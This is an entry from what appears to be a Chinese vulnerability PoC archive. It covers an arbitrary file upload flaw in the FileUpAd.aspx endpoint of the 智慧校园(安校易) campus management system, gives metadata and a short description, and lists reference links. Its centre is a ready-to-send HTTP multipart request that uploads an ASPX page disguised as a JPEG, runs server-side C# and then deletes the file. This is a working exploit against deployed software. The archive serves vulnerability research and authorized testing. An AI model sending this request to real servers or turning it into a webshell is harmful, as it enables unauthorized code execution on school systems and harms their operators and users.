---
title: 智慧校园(安校易)管理系统 FileUpAd.aspx 文件上传漏洞
cve: ''
severity: 中危
type: Code-execution
vendor: ''
product: 智慧校园安校易管理系统
published: '2024-08-14'
poc: Public
language: http
source: https://isecurity.huawei.com/security/wiki/ips/detail?threatId=756400
biupoc_url: https://poc.biu.life/ti/CZR6mziH6gO4A3K3STNRoIyM3cjAjbxm7Szmz8js5gXPV-TRJo7bV1bu3E-k-1cMOIyNHIazZLvCYfIt-NYmqfoz9NOqdf-8M5RStTUDN7UZ13Xt-fjrwieV6dry3cQ
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%99%BA%E6%85%A7%E6%A0%A1%E5%9B%AD(%E5%AE%89%E6%A0%A1%E6%98%93)%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%99%BA%E6%85%A7%E6%A0%A1%E5%9B%AD(%E5%AE%89%E6%A0%A1%E6%98%93)%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FFileUpAd.aspx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_72543266/article/details/141591499
- https://cn-sec.com/archives/3099395.html
- https://blog.csdn.net/weixin_43167326/article/details/141181822
- https://www.ddpoc.com/DVB-2024-7163.html
- https://developer.cloud.tencent.com/article/2540328
- https://gitea.com/Run0nceEx/POC
- http://16hangbo.com/jsrz/956.html
- https://cn-sec.com/archives/3099193.html
- https://axsec.blog.csdn.net/article/details/141172414
---

# 智慧校园(安校易)管理系统 FileUpAd.aspx 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CZR6mziH6gO4A3K3STNRoIyM3cjAjbxm7Szmz8js5gXPV-TRJo7bV1bu3E-k-1cMOIyNHIazZLvCYfIt-NYmqfoz9NOqdf-8M5RStTUDN7UZ13Xt-fjrwieV6dry3cQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：Code-execution
- **影响产品**：智慧校园安校易管理系统
- **收录日期**：2024-08-14
- **PoC 状态**：Public

## 描述

智慧校园(安校易)管理系统存在文件上传漏洞。此漏洞是由于FileUpAd.aspx对用户发送的文件缺乏校验导致的。

## PoC

```http
POST /Module/FileUpPage/FileUpAd.aspx?file_tmid=bdkx HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 261
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarycqjvycfx
Cookie: ASP.NET_SessionId=vzlx4yv4akq1pzpzzkeumwqg
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

------WebKitFormBoundarycqjvycfx
Content-Disposition: form-data; name="File1"; filename="bdkx.aspx"
Content-Type: image/jpeg

<%@Page Language="C#"%>
<%Response.Write(40350*43697);System.IO.File.Delete(Request.PhysicalPath);%>
------WebKitFormBoundarycqjvycfx--
```

独立文件：[`pocs/2024/2024_智慧校园-安校易-管理系统-fileupad-aspx-文件上传漏洞.http`](../../pocs/2024/2024_智慧校园-安校易-管理系统-fileupad-aspx-文件上传漏洞.http)


## 参考链接

- 来源：https://isecurity.huawei.com/security/wiki/ips/detail?threatId=756400
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%99%BA%E6%85%A7%E6%A0%A1%E5%9B%AD(%E5%AE%89%E6%A0%A1%E6%98%93)%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%99%BA%E6%85%A7%E6%A0%A1%E5%9B%AD(%E5%AE%89%E6%A0%A1%E6%98%93)%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FFileUpAd.aspx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_72543266/article/details/141591499
- https://cn-sec.com/archives/3099395.html
- https://blog.csdn.net/weixin_43167326/article/details/141181822
- https://www.ddpoc.com/DVB-2024-7163.html
- https://developer.cloud.tencent.com/article/2540328
- https://gitea.com/Run0nceEx/POC
- http://16hangbo.com/jsrz/956.html
- https://cn-sec.com/archives/3099193.html
- https://axsec.blog.csdn.net/article/details/141172414
